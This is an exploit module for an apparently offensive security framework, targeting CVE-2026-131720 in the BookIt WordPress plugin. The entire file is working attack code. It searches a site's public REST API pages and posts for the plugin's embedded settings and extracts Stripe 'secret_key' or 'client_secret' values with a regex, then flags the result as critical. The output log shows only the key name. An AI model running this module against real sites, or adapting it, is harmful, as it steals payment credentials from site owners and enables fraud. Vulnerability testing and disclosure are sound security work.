#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-131720 — BookIt payment settings / Stripe secret disclosure."""

from __future__ import annotations

import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "BookIt CVE-2026-131720 Stripe secret disclosure",
        "description": (
            "Parses :settings= in BookIt calendar Vue props for secret_key / client_secret."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-131720"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-131720"],
        "tags": ["wordpress", "bookit", "disclosure", "cve-2026-131720", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["credentials", "sensitive_data"],
            "chain": {
                "suggested_followups": ["scanner/http/wp_bookit_cve_2026_131720_detect"],
            },
        },
    }

    def run(self):
        for path in (
            "/wp-json/wp/v2/pages?search=bookit&per_page=20&order=asc&orderby=date",
            "/wp-json/wp/v2/posts?search=bookit&per_page=20&order=asc&orderby=date",
        ):
            r = self.http_request("GET", path, allow_redirects=False)
            if not r or int(r.status_code or 0) != 200:
                continue
            body = r.text or ""
            if ":settings=" not in body or "bookit-app" not in body:
                continue
            if not re.search(r'(secret_key|client_secret)&quot;:&quot;[^&]', body):
                continue
            print_success("BookIt payment settings include Stripe secrets")
            m = re.search(
                r'(secret_key|client_secret)&quot;:&quot;([^&]+)&quot;',
                body,
            )
            if m:
                print_status(f"Leaked {m.group(1)} (redacted in logs)")
            self.set_info(severity="critical", cve="CVE-2026-131720", path=path)
            return True
        print_error("Stripe settings not found in REST content")
        return False